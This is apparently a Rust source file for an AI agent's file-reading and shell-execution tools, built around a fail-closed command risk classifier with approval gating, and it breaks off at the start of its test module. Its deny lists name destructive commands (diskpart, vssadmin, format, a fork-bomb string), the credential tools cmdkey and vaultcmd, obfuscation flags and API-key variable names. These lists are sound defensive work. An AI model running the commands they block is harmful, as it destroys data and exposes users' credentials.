//! 許可フォルダ限定テキスト読み取りツール（`list_folder_files` / `read_text_file`）および
//! Fail-Closed 静的危険度分類・3 段階承認ゲート連携付きシェル実行ツール（`run_shell_command`）。

use std::fs;
use std::io::Read as _;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::Ordering;
use std::thread;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

use crate::ai::media_inspector::AllowedFolderScope;
use crate::ai::provider::{AgentRuntimeSettings, ShellExecutionApprovalMode};
use crate::ai::toolbox::ToolExecutionContext;
use crate::core::logging::redact_sensitive_text;
use crate::core::{ENV_SETTINGS_DIR, app_settings_dir, legacy_user_config_file_path};

/// `stdout` / `stderr` および `read_text_file` の最大読み取りバイト数（64 KiB）。
pub const MAX_TOOL_TEXT_OUTPUT_BYTES: usize = 64 * 1024;

/// `list_folder_files` の既定・最大エントリ数。
const DEFAULT_LIST_MAX_ENTRIES: usize = 200;
const HARD_LIST_MAX_ENTRIES: usize = 1000;

/// 子シェル起動時に必ず `env_remove` する機密環境変数一覧（API キー + 設定ディレクトリ上書き変数）。
pub const SHELL_STRIPPED_ENV_VARS: &[&str] = &[
    "GEMINI_API_KEY",
    "OPENAI_API_KEY",
    "OPENROUTER_API_KEY",
    "ANTHROPIC_API_KEY",
    "HF_TOKEN",
    ENV_SETTINGS_DIR,
];

/// 利用するシェル種別。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ShellKind {
    /// PowerShell（Windows では `pwsh` → `powershell.exe`、`-NoProfile -NonInteractive` 必須）。
    #[default]
    Powershell,
    /// Windows コマンドプロンプト（`cmd.exe`）。
    Cmd,
}

impl ShellKind {
    /// ログ・JSON 出力用の識別文字列を返す。
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Powershell => "powershell",
            Self::Cmd => "cmd",
        }
    }

    /// 文字列からシェル種別をパースする。
    ///
    /// # Errors
    ///
    /// `powershell` / `cmd` 以外が渡された場合。
    pub fn parse(raw: &str) -> Result<Self, String> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "" | "powershell" | "pwsh" => Ok(Self::Powershell),
            "cmd" | "cmd.exe" => Ok(Self::Cmd),
            other => Err(format!(
                "run_shell_command: unsupported shell `{other}` (expected \"powershell\" or \"cmd\")"
            )),
        }
    }
}

/// シェルコマンドの Fail-Closed 静的危険度分類。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ShellCommandRisk {
    /// 厳格なホワイトリストに完全一致する読み取り専用コマンド（許可フォルダ内）。
    ReadOnlySafe,
    /// 許可フォルダ内のファイル変更・ネットワーク取得・アーカイブ展開・未分類コマンド。
    ModerateMutation,
    /// 削除・難読化・動的評価・許可フォルダ外 `working_dir`・システム領域操作。
    HighRisk,
    /// 破壊的操作・OS 資格情報・解決済み設定ディレクトリ／API キー参照（全モードで即拒否）。
    Blocked,
}

impl ShellCommandRisk {
    /// JSON / 監査ログ向けの固定文字列を返す。
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::ReadOnlySafe => "read_only_safe",
            Self::ModerateMutation => "moderate_mutation",
            Self::HighRisk => "high_risk",
            Self::Blocked => "blocked",
        }
    }

    /// 承認カード上の日本語推定影響ラベルを返す。
    #[must_use]
    pub const fn estimated_impact(self) -> &'static str {
        match self {
            Self::ReadOnlySafe => "読み取り専用（許可フォルダ内のファイル一覧・テキスト閲覧）",
            Self::ModerateMutation => {
                "ファイル変更・アーカイブ展開・ネットワーク通信・未分類コマンドの実行を伴う可能性があります"
            }
            Self::HighRisk => {
                "削除・動的評価・難読化・許可フォルダ外アクセス等の高リスク操作を含みます"
            }
            Self::Blocked => "破壊的操作または機密設定への参照のため実行禁止（Blocked）",
        }
    }
}

/// 承認カードへ構造化表示するためのシェル実行プレビュー（240 文字切り捨て禁止・全文表示用）。
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ShellApprovalPreview {
    /// 実行予定のコマンド全文（切り捨てなし）。
    pub command_full: String,
    /// シェル種別（`powershell` / `cmd`）。
    pub shell: String,
    /// 解決済み作業ディレクトリ。
    pub working_dir: String,
    /// 判定された危険度識別子（`read_only_safe` / `moderate_mutation` / `high_risk`）。
    pub risk_level: String,
    /// 推定影響の短い説明文。
    pub estimated_impact: String,
}

/// 承認モード × 危険度に基づく動的承認判定結果。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellApprovalDecision {
    /// 承認カードを出さずに即時自動実行する。
    AutoExecute,
    /// ユーザーへ承認カードを表示し、明示許可を待つ（`Autopilot` モードより優先）。
    RequireApproval(ShellApprovalPreview),
    /// いかなるモードでも即座にエラー拒否する（承認カードを出さない）。
    RejectBlocked(String),
}

/// `ShellExecutionApprovalMode` と `ShellCommandRisk` のマトリクスから承認要否を判定する純粋関数。
#[must_use]
pub const fn requires_user_approval(
    mode: ShellExecutionApprovalMode,
    risk: ShellCommandRisk,
) -> Option<bool> {
    match risk {
        ShellCommandRisk::Blocked => None,
        ShellCommandRisk::HighRisk => Some(true),
        ShellCommandRisk::ModerateMutation => match mode {
            ShellExecutionApprovalMode::AutoSafe => Some(false),
            ShellExecutionApprovalMode::AskOnRisky | ShellExecutionApprovalMode::AlwaysAsk => {
                Some(true)
            }
        },
        ShellCommandRisk::ReadOnlySafe => match mode {
            ShellExecutionApprovalMode::AutoSafe | ShellExecutionApprovalMode::AskOnRisky => {
                Some(false)
            }
            ShellExecutionApprovalMode::AlwaysAsk => Some(true),
        },
    }
}

/// 解決済みの保護対象設定ディレクトリ一覧を収集する。
#[must_use]
pub fn collect_protected_settings_dirs() -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Some(dir) = app_settings_dir() {
        push_normalized_dir(&mut out, dir);
    }
    if let Some(legacy_file) = legacy_user_config_file_path("ai_settings.json")
        && let Some(parent) = legacy_file.parent()
    {
        push_normalized_dir(&mut out, parent.to_path_buf());
    }
    out
}

fn push_normalized_dir(out: &mut Vec<PathBuf>, dir: PathBuf) {
    let canonical = fs::canonicalize(&dir).unwrap_or(dir);
    if !out.contains(&canonical) {
        out.push(canonical);
    }
}

fn normalize_path_for_match(path: &Path) -> String {
    let s = path.to_string_lossy().replace('\\', "/");
    let stripped = s.strip_prefix("//?/").unwrap_or(&s);
    stripped.trim_end_matches('/').to_ascii_lowercase()
}

fn is_path_under_any_dir(candidate: &Path, dirs: &[PathBuf]) -> bool {
    let resolved = fs::canonicalize(candidate).unwrap_or_else(|_| candidate.to_path_buf());
    let norm_cand = normalize_path_for_match(&resolved);
    dirs.iter().any(|dir| {
        let norm_dir = normalize_path_for_match(dir);
        !norm_dir.is_empty()
            && (norm_cand == norm_dir || norm_cand.starts_with(&format!("{norm_dir}/")))
    })
}

/// `run_shell_command` の `working_dir` を既定解決し、保護設定ディレクトリおよび許可フォルダ境界を判定する。
///
/// # Errors
///
/// 指定ディレクトリが存在しない、または保護対象設定ディレクトリ配下の場合にエラーを返す。
pub fn resolve_shell_working_dir(
    raw_working_dir: Option<&str>,
    scope: &AllowedFolderScope,
    project_dir: Option<&Path>,
    protected_dirs: &[PathBuf],
) -> Result<(PathBuf, bool), String> {
    let default_dir = project_dir
        .filter(|p| p.is_dir())
        .map(Path::to_path_buf)
        .or_else(|| scope.roots().first().cloned())
        .or_else(|| std::env::current_dir().ok())
        .ok_or_else(|| "run_shell_command: failed to resolve default working_dir".to_owned())?;

    let target = match raw_working_dir.map(str::trim).filter(|s| !s.is_empty()) {
        Some(raw) => {
            let p = PathBuf::from(raw);
            if p.is_absolute() {
                p
            } else {
                default_dir.join(p)
            }
        }
        None => default_dir,
    };

    if !target.is_dir() {
        return Err(format!(
            "run_shell_command: working_dir does not exist or is not a directory: {}",
            target.display()
        ));
    }

    let canonical = fs::canonicalize(&target).unwrap_or(target);
    if is_path_under_any_dir(&canonical, protected_dirs) {
        return Err(format!(
            "run_shell_command: working_dir inside protected settings directory is blocked: {}",
            canonical.display()
        ));
    }

    let within_scope = scope.validate_path(&canonical).is_ok();
    Ok((canonical, within_scope))
}

/// シェルコマンドを Fail-Closed 原則で静的分類する。
///
/// 1. 破壊的操作・OS 資格情報・解決済み設定ディレクトリ／`ai_settings.json`／機密環境変数参照は `Blocked`。
/// 2. 許可フォルダ外 `working_dir`、難読化・動的評価・再帰削除・システム領域操作は `HighRisk`。
/// 3. 厳格な単一／安全パイプの読み取り専用ホワイトリストに完全一致した場合のみ `ReadOnlySafe`。
/// 4. それ以外の未分類・変更・ネットワーク操作はすべて `ModerateMutation` へ倒す（Fail-Closed）。
#[must_use]
pub fn classify_shell_command(
    command: &str,
    shell: ShellKind,
    working_dir_within_scope: bool,
    protected_settings_dirs: &[PathBuf],
) -> ShellCommandRisk {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return ShellCommandRisk::Blocked;
    }

    let lower = trimmed.to_ascii_lowercase();
    let lower_slash = lower.replace('\\', "/");

    if is_blocked_command(&lower, &lower_slash, protected_settings_dirs) {
        return ShellCommandRisk::Blocked;
    }

    if !working_dir_within_scope || is_high_risk_command(&lower, &lower_slash) {
        return ShellCommandRisk::HighRisk;
    }

    if is_strict_read_only_safe(trimmed, shell) {
        return ShellCommandRisk::ReadOnlySafe;
    }

    ShellCommandRisk::ModerateMutation
}

fn is_blocked_command(lower: &str, lower_slash: &str, protected_dirs: &[PathBuf]) -> bool {
    // 破壊的 OS コマンド・フォークボム
    let blocked_tokens = [
        "diskpart",
        "vssadmin",
        "restart-computer",
        "stop-computer",
        "shutdown ",
        "shutdown.exe",
        "format.com",
        "cmdkey",
        "vaultcmd",
        ":(){ :|:& };:",
        "%0|%0",
    ];
    if blocked_tokens.iter().any(|tok| lower.contains(tok)) {
        return true;
    }
    if has_command_word(lower, "format") || lower == "shutdown" {
        return true;
    }

    // 機密設定ファイル・API キー環境変数・環境変数経由設定参照のブロック
    let secret_patterns = [
        "ai_settings.json",
        "sea_settings_dir",
        "$env:appdata",
        "%appdata%",
        "settings/",
        "gemini_api_key",
        "openai_api_key",
        "openrouter_api_key",
        "anthropic_api_key",
        "hf_token",
    ];
    if secret_patterns.iter().any(|pat| lower_slash.contains(pat)) {
        return true;
    }

    // 解決済み実設定ディレクトリへの参照ブロック
    for dir in protected_dirs {
        let norm = normalize_path_for_match(dir);
        if !norm.is_empty() && lower_slash.contains(&norm) {
            return true;
        }
    }

    false
}

fn is_high_risk_command(lower: &str, lower_slash: &str) -> bool {
    // 難読化・動的評価・権限／レジストリ／タスク操作
    let high_risk_substrings = [
        "invoke-expression",
        "-encodedcommand",
        "-enc ",
        "-ec ",
        "frombase64string",
        "add-type",
        "start-process",
        "regedit",
        "bcdedit",
        "schtasks",
        "icacls",
        "takeown",
        "hklm:",
        "hkcu:",
        "c:/windows",
        "system32",
        "program files",
        "/etc/",
        "/usr/",
        "/bin/",
        "rm -rf",
        "rm -fr",
        "del /s",
        "erase /s",
        "rmdir /s",
        "rd /s",
        "net user",
        "net localgroup",
    ];
    if high_risk_substrings
        .iter()
        .any(|pat| lower_slash.contains(pat) || lower.contains(pat))
    {
        return true;
    }

    if has_command_word(lower, "iex")
        || has_command_word(lower, "saps")
        || has_command_word(lower, "reg")
        || has_command_word(lower, "reg.exe")
    {
        return true;
    }

    // Remove-Item + -Recurse / -r / -Force
    if (has_command_word(lower, "remove-item")
        || has_command_word(lower, "ri")
        || has_command_word(lower, "rm")
        || has_command_word(lower, "del")
        || has_command_word(lower, "rmdir"))
        && (lower.contains("-recurse")
            || lower.contains(" -r ")
            || lower.ends_with(" -r")
            || lower.contains("-force")
            || lower.contains("/s")
            || lower.contains("/q"))
    {
        return true;
    }

    false
}

fn has_command_word(lower: &str, word: &str) -> bool {
    lower
        .split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')' | '"'))
        .any(|tok| tok == word)
}

fn is_strict_read_only_safe(command: &str, shell: ShellKind) -> bool {
    // 連結・リダイレクト・サブ式・難読化・スクリプトブロック・改行を 1 つでも含めば Fail-Closed で不許可
    if command.contains('\n')
        || command.contains('\r')
        || command.contains(';')
        || command.contains('&')
        || command.contains('>')
        || command.contains('<')
        || command.contains("$(")
        || command.contains('`')
        || command.contains('{')
        || command.contains('}')
        || command.contains('%')
        || command.contains("||")
    {
        return false;
    }

    // PowerShell 環境変数／レジストリプロバイダ参照やネットワーク・実行系エイリアスを除外
    let lower = command.to_ascii_lowercase();
    for forbidden in [
        "env:",
        "cert:",
        "alias:",
        "function:",
        "curl",
        "wget",
        "irm",
        "iwr",
        "invoke-webrequest",
        "invoke-restmethod",
        "sal",
        "set-alias",
        "start",
        "cmd",
        "powershell",
        "pwsh",
        "python",
        "node",
        "bash",
        "sh",
    ] {
        if has_command_word(&lower, forbidden) || lower.contains("env:") {
            return false;
        }
    }

    // パイプ区切り（最大 4 段）を各ステージごとに厳格ホワイトリスト照合
    let stages: Vec<&str> = command.split('|').map(str::trim).collect();
    if stages.is_empty() || stages.len() > 4 || stages.iter().any(|s| s.is_empty()) {
        return false;
    }

    for (idx, stage) in stages.iter().enumerate() {
        let Some(first_word) = stage.split_whitespace().next() else {
            return false;
        };
        let cmd_lower = first_word
            .trim_matches('"')
            .trim_matches('\'')
            .to_ascii_lowercase();
        if !is_allowed_read_only_stage(shell, idx, &cmd_lower) {
            return false;
        }
    }

    true
}

fn is_allowed_read_only_stage(shell: ShellKind, stage_idx: usize, cmd_lower: &str) -> bool {
    match shell {
        ShellKind::Powershell => {
            if stage_idx == 0 {
                matches!(
                    cmd_lower,
                    "get-childitem"
                        | "gci"
                        | "ls"
                        | "dir"
                        | "get-content"
                        | "gc"
                        | "cat"
                        | "type"
                        | "select-string"
                        | "sls"
                        | "test-path"
                        | "get-item"
                        | "gi"
                        | "get-location"
                        | "pwd"
                        | "resolve-path"
                )
            } else {
                matches!(
                    cmd_lower,
                    "select-object"
                        | "select"
                        | "measure-object"
                        | "measure"
                        | "sort-object"
                        | "sort"
                        | "select-string"
                        | "sls"
                        | "findstr"
                        | "format-table"
                        | "ft"
                        | "format-list"
                        | "fl"
                        | "out-string"
                )
            }
        }
        ShellKind::Cmd => {
            if stage_idx == 0 {
                matches!(cmd_lower, "dir" | "type" | "findstr" | "where")
            } else {
                matches!(cmd_lower, "findstr" | "find" | "sort")
            }
        }
    }
}

/// `agent_host.rs` から呼ばれる `run_shell_command` の動的承認ゲート評価。
///
/// `ShellExecutionApprovalMode` を `AiApprovalMode::Autopilot` より優先して適用する。
#[must_use]
pub fn evaluate_shell_tool_gate(
    args: &Value,
    scope: &AllowedFolderScope,
    project_dir: Option<&Path>,
    runtime_settings: &AgentRuntimeSettings,
) -> ShellApprovalDecision {
    let command = match args.get("command").and_then(Value::as_str).map(str::trim) {
        Some(c) if !c.is_empty() => c,
        _ => {
            return ShellApprovalDecision::RejectBlocked(
                "run_shell_command: non-empty string `command` is required".to_owned(),
            );
        }
    };
    let shell = match args.get("shell").and_then(Value::as_str) {
        Some(raw) => match ShellKind::parse(raw) {
            Ok(s) => s,
            Err(err) => return ShellApprovalDecision::RejectBlocked(err),
        },
        None => ShellKind::Powershell,
    };

    let protected_dirs = collect_protected_settings_dirs();
    let (resolved_dir, within_scope) = match resolve_shell_working_dir(
        args.get("working_dir").and_then(Value::as_str),
        scope,
        project_dir,
        &protected_dirs,
    ) {
        Ok(res) => res,
        Err(err) => return ShellApprovalDecision::RejectBlocked(err),
    };

    let risk = classify_shell_command(command, shell, within_scope, &protected_dirs);
    match requires_user_approval(runtime_settings.shell_approval_mode, risk) {
        None => ShellApprovalDecision::RejectBlocked(format!(
            "run_shell_command: command was blocked by security policy (risk={})",
            risk.as_str()
        )),
        Some(false) => ShellApprovalDecision::AutoExecute,
        Some(true) => ShellApprovalDecision::RequireApproval(ShellApprovalPreview {
            command_full: command.to_owned(),
            shell: shell.as_str().to_owned(),
            working_dir: resolved_dir.display().to_string(),
            risk_level: risk.as_str().to_owned(),
            estimated_impact: risk.estimated_impact().to_owned(),
        }),
    }
}

/// UTF-8 境界を壊さずにバイト列を最大 `max_bytes` へ安全変換・切り詰めする。
#[must_use]
pub fn decode_and_truncate_utf8_safe(bytes: &[u8], max_bytes: usize) -> (String, bool) {
    let was_truncated = bytes.len() > max_bytes;
    let slice = if was_truncated {
        &bytes[..max_bytes]
    } else {
        bytes
    };
    // 末尾がマルチバイト UTF-8 の途中なら境界まで巻き戻す
    let text = match std::str::from_utf8(slice) {
        Ok(s) => s.to_owned(),
        Err(err) => {
            if err.error_len().is_none() {
                // 切り詰めによる末尾不完全シーケンスのみなら有効部分までをそのまま利用
                std::str::from_utf8(&slice[..err.valid_up_to()])
                    .unwrap_or("")
                    .to_owned()
            } else {
                String::from_utf8_lossy(slice).into_owned()
            }
        }
    };
    (text, was_truncated)
}

fn spawn_capped_reader<R: std::io::Read + Send + 'static>(
    mut reader: R,
    limit: usize,
) -> thread::JoinHandle<(Vec<u8>, bool)> {
    thread::spawn(move || {
        let mut buf = Vec::new();
        let mut chunk = [0_u8; 4096];
        let mut truncated = false;
        loop {
            match reader.read(&mut chunk) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if buf.len() < limit {
                        let remain = limit - buf.len();
                        let take = n.min(remain);
                        buf.extend_from_slice(&chunk[..take]);
                        if n > remain {
                            truncated = true;
                        }
                    } else {
                        truncated = true;
                    }
                }
            }
        }
        (buf, truncated)
    })
}

// 非 Windows 環境では `ShellKind::Cmd` が `Err` を返すため共通シグネチャとして `Result` を維持する
#[cfg_attr(target_os = "windows", allow(clippy::unnecessary_wraps))]
fn build_shell_command_invocation(
    shell: ShellKind,
    command: &str,
) -> Result<(String, Vec<String>), String> {
    #[cfg(target_os = "windows")]
    {
        match shell {
            ShellKind::Powershell => {
                let exe = if Command::new("pwsh")
                    .arg("-NoProfile")
                    .arg("-NonInteractive")
                    .arg("-Version")
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .status()
                    .is_ok()
                {
                    "pwsh".to_owned()
                } else {
                    "powershell.exe".to_owned()
                };
                let wrapped = format!(
                    "[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; $OutputEncoding = [System.Text.Encoding]::UTF8; {command}"
                );
                Ok((
                    exe,
                    vec![
                        "-NoProfile".to_owned(),
                        "-NonInteractive".to_owned(),
                        "-Command".to_owned(),
                        wrapped,
                    ],
                ))
            }
            ShellKind::Cmd => Ok((
                "cmd.exe".to_owned(),
                vec!["/C".to_owned(), format!("chcp 65001 >nul & {command}")],
            )),
        }
    }
    #[cfg(not(target_os = "windows"))]
    {
        match shell {
            ShellKind::Powershell => {
                if Command::new("pwsh")
                    .arg("-NoProfile")
                    .arg("-NonInteractive")
                    .arg("-Version")
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .status()
                    .is_ok()
                {
                    Ok((
                        "pwsh".to_owned(),
                        vec![
                            "-NoProfile".to_owned(),
                            "-NonInteractive".to_owned(),
                            "-Command".to_owned(),
                            command.to_owned(),
                        ],
                    ))
                } else {
                    Ok(("sh".to_owned(), vec!["-c".to_owned(), command.to_owned()]))
                }
            }
            ShellKind::Cmd => Err(
                "run_shell_command: `cmd` shell is only available on Windows; use `powershell` or `list_folder_files`/`read_text_file`"
                    .to_owned(),
            ),
        }
    }
}

/// `run_shell_command` ホストツールを実行する。
///
/// ツール実行直前にも `Blocked` 再検証・機密環境変数隔離・タイムアウト強制終了・
/// 64 KiB UTF-8 境界切り詰め・`redact_sensitive_text` 出力マスク・監査ログ記録を必ず行う。
///
/// # Errors
///
/// 引数不正、`Blocked` 判定、`working_dir` 不正、または子プロセス起動失敗時。
#[allow(clippy::too_many_lines)]
pub fn execute_run_shell_command(
    args: &Value,
    ctx: &mut ToolExecutionContext<'_>,
) -> Result<Value, String> {
    let command = args
        .get("command")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| "run_shell_command: non-empty string `command` is required".to_owned())?;
    let shell = match args.get("shell").and_then(Value::as_str) {
        Some(raw) => ShellKind::parse(raw)?,
        None => ShellKind::Powershell,
    };
    let default_timeout = ctx.runtime_settings.shell_timeout_secs.clamp(5, 120);
    let timeout_secs = args
        .get("timeout_secs")
        .and_then(Value::as_u64)
        .map_or(default_timeout, |v| v.clamp(5, 120));

    let protected_dirs = collect_protected_settings_dirs();
    let (working_dir, within_scope) = resolve_shell_working_dir(
        args.get("working_dir").and_then(Value::as_str),
        ctx.folder_scope,
        ctx.project_dir,
        &protected_dirs,
    )?;

    let risk = classify_shell_command(command, shell, within_scope, &protected_dirs);
    if risk == ShellCommandRisk::Blocked {
        return Err(
            "run_shell_command: command was blocked by security policy (risk=blocked)".to_owned(),
        );
    }

    let (program, prog_args) = build_shell_command_invocation(shell, command)?;
    let mut cmd = Command::new(&program);
    cmd.args(&prog_args)
        .current_dir(&working_dir)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    // API キーおよび設定ディレクトリ上書き環境変数を子プロセスへ一切継承しない
    for env_key in SHELL_STRIPPED_ENV_VARS {
        cmd.env_remove(env_key);
    }

    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt as _;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        cmd.creation_flags(CREATE_NO_WINDOW);
    }

    let started = Instant::now();
    let mut child = cmd
        .spawn()
        .map_err(|err| format!("run_shell_command: failed to spawn `{program}`: {err}"))?;

    let stdout_handle = child
        .stdout
        .take()
        .map(|out| spawn_capped_reader(out, MAX_TOOL_TEXT_OUTPUT_BYTES));
    let stderr_handle = child
        .stderr
        .take()
        .map(|err| spawn_capped_reader(err, MAX_TOOL_TEXT_OUTPUT_BYTES));

    let timeout = Duration::from_secs(timeout_secs);
    let mut timed_out = false;
    let mut exit_code: Option<i32> = None;

    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                exit_code = status.code();
                break;
            }
            Ok(None) => {
                let cancelled = ctx
                    .cancelled
                    .is_some_and(|flag| flag.load(Ordering::Relaxed));
                if started.elapsed() >= timeout || cancelled {
                    timed_out = started.elapsed() >= timeout;
                    let _ = child.kill();
                    let _ = child.wait();
                    break;
                }
                thread::sleep(Duration::from_millis(20));
            }
            Err(err) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!(
                    "run_shell_command: failed while waiting for child process: {err}"
                ));
            }
        }
    }

    let (stdout_raw, stdout_trunc) = stdout_handle
        .and_then(|h| h.join().ok())
        .unwrap_or_else(|| (Vec::new(), false));
    let (stderr_raw, stderr_trunc) = stderr_handle
        .and_then(|h| h.join().ok())
        .unwrap_or_else(|| (Vec::new(), false));

    let (stdout_decoded, out_dec_trunc) =
        decode_and_truncate_utf8_safe(&stdout_raw, MAX_TOOL_TEXT_OUTPUT_BYTES);
    let (stderr_decoded, err_dec_trunc) =
        decode_and_truncate_utf8_safe(&stderr_raw, MAX_TOOL_TEXT_OUTPUT_BYTES);

    // 多層防御: LLM へ返却する前にも必ず機密パターンをマスクする
    let stdout_safe = redact_sensitive_text(&stdout_decoded);
    let stderr_safe = redact_sensitive_text(&stderr_decoded);
    let truncated = stdout_trunc || stderr_trunc || out_dec_trunc || err_dec_trunc;
    let elapsed_ms = started.elapsed().as_millis();
    let approval_mode_str = ctx.runtime_settings.shell_approval_mode.as_str();

    let audit_msg = format!(
        "shell={} risk={} approval_mode={} exit_code={:?} timed_out={} elapsed_ms={} cwd={} cmd={}",
        shell.as_str(),
        risk.as_str(),
        approval_mode_str,
        exit_code,
        timed_out,
        elapsed_ms,
        working_dir.display(),
        redact_sensitive_text(command),
    );
    crate::core::logging::log_info("ai.shell_tool", &audit_msg);

    Ok(json!({
        "exit_code": exit_code,
        "timed_out": timed_out,
        "stdout": stdout_safe,
        "stderr": stderr_safe,
        "truncated": truncated,
        "shell": shell.as_str(),
        "working_dir": working_dir.display().to_string(),
        "risk_level": risk.as_str(),
        "approval_mode": approval_mode_str,
    }))
}

/// 許可フォルダ（`AllowedFolderScope`）内のファイル・サブディレクトリ一覧を安全に返す（`list_folder_files`）。
///
/// # Errors
///
/// 許可フォルダ未設定・許可範囲外パス・ディレクトリ読み取り失敗時。
pub fn execute_list_folder_files(
    args: &Value,
    ctx: &mut ToolExecutionContext<'_>,
) -> Result<Value, String> {
    let max_entries = args
        .get("max_entries")
        .and_then(Value::as_u64)
        .and_then(|v| usize::try_from(v).ok())
        .map_or(DEFAULT_LIST_MAX_ENTRIES, |v| {
            v.clamp(1, HARD_LIST_MAX_ENTRIES)
        });
    let glob_filter = args
        .get("glob")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_ascii_lowercase);

    let target_dir = match args
        .get("dir")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        Some(raw) => ctx
            .folder_scope
            .validate_path(Path::new(raw))
            .map_err(|e| format!("list_folder_files: {e}"))?,
        None => ctx
            .folder_scope
            .roots()
            .first()
            .cloned()
            .ok_or_else(|| "list_folder_files: no allowed folder is attached".to_owned())?,
    };

    if !target_dir.is_dir() {
        return Err(format!(
            "list_folder_files: target is not a directory: {}",
            target_dir.display()
        ));
    }

    let mut raw_entries: Vec<(PathBuf, bool, u64)> = Vec::new();
    let rd = fs::read_dir(&target_dir)
        .map_err(|e| format!("list_folder_files: failed to read dir: {e}"))?;
    for entry_res in rd {
        let Ok(entry) = entry_res else {
            continue;
        };
        let path = entry.path();
        if ctx.folder_scope.validate_path(&path).is_err() {
            continue;
        }
        let Ok(meta) = entry.metadata() else {
            continue;
        };
        if let Some(ref pat) = glob_filter {
            let name = entry.file_name().to_string_lossy().to_ascii_lowercase();
            if !simple_glob_match(pat, &name) {
                continue;
            }
        }
        raw_entries.push((
            path,
            meta.is_dir(),
            if meta.is_dir() { 0 } else { meta.len() },
        ));
    }
    raw_entries.sort_by(|a, b| a.0.cmp(&b.0));

    let truncated = raw_entries.len() > max_entries;
    let entries: Vec<Value> = raw_entries
        .into_iter()
        .take(max_entries)
        .map(|(p, is_dir, size_bytes)| {
            json!({
                "path": p.display().to_string(),
                "is_dir": is_dir,
                "size_bytes": size_bytes,
            })
        })
        .collect();

    Ok(json!({
        "dir": target_dir.display().to_string(),
        "entries": entries,
        "truncated": truncated,
    }))
}

fn simple_glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0_usize, 0_usize);
    let (mut star_p, mut star_t) = (None, 0_usize);
    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_p = Some(pi);
            pi += 1;
            star_t = ti;
        } else if let Some(sp) = star_p {
            pi = sp + 1;
            star_t += 1;
            ti = star_t;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

/// 許可フォルダ（`AllowedFolderScope`）内のテキストファイルを安全に読み取る（`read_text_file`）。
///
/// バイナリファイル（NUL バイト含む）を拒否し、最大 `64 KiB` の UTF-8 境界切り詰めおよび
/// `redact_sensitive_text` による機密マスクを適用して返す。
///
/// # Errors
///
/// 許可範囲外パス・保護設定ファイル参照・非ファイル・バイナリファイル・読み取り失敗時。
pub fn execute_read_text_file(
    args: &Value,
    ctx: &mut ToolExecutionContext<'_>,
) -> Result<Value, String> {
    let raw_path = args
        .get("path")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| "read_text_file: non-empty string `path` is required".to_owned())?;
    let max_bytes = args
        .get("max_bytes")
        .and_then(Value::as_u64)
        .and_then(|v| usize::try_from(v).ok())
        .map_or(MAX_TOOL_TEXT_OUTPUT_BYTES, |v| {
            v.clamp(256, MAX_TOOL_TEXT_OUTPUT_BYTES)
        });

    let safe_path = ctx
        .folder_scope
        .validate_path(Path::new(raw_path))
        .map_err(|e| format!("read_text_file: {e}"))?;
    let protected_dirs = collect_protected_settings_dirs();
    if is_path_under_any_dir(&safe_path, &protected_dirs)
        || safe_path
            .file_name()
            .and_then(|n| n.to_str())
            .is_some_and(|n| n.eq_ignore_ascii_case("ai_settings.json"))
    {
        return Err("read_text_file: reading protected settings file is blocked".to_owned());
    }
    if !safe_path.is_file() {
        return Err(format!(
            "read_text_file: target is not a regular file: {}",
            safe_path.display()
        ));
    }

    let mut file = fs::File::open(&safe_path)
        .map_err(|e| format!("read_text_file: failed to open file: {e}"))?;
    let mut raw = Vec::with_capacity(max_bytes.min(8192) + 1);
    file.by_ref()
        .take(u64::try_from(max_bytes + 1).unwrap_or(u64::MAX))
        .read_to_end(&mut raw)
        .map_err(|e| format!("read_text_file: failed to read file: {e}"))?;

    let probe_len = raw.len().min(8192);
    if raw[..probe_len].contains(&0_u8) {
        return Err("read_text_file: binary file is not supported".to_owned());
    }

    let encoding = if std::str::from_utf8(&raw[..raw.len().min(max_bytes)]).is_ok() {
        "utf-8"
    } else {
        "utf-8-lossy"
    };
    let (decoded, truncated) = decode_and_truncate_utf8_safe(&raw, max_bytes);
    let safe_content = redact_sensitive_text(&decoded);

    Ok(json!({
        "path": safe_path.display().to_string(),
        "content": safe_content,
        "truncated": truncated,
        "encoding": encoding,
    }))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ai::toolbox::DraftSandbox;
    use crate::timeline::document::ProjectDocument;

    #[test]
    fn classify_shell_command_enforces_fail_closed_whitelist_and_blocked_paths() {
        let protected = vec![PathBuf::from("C:/app/custom_settings")];
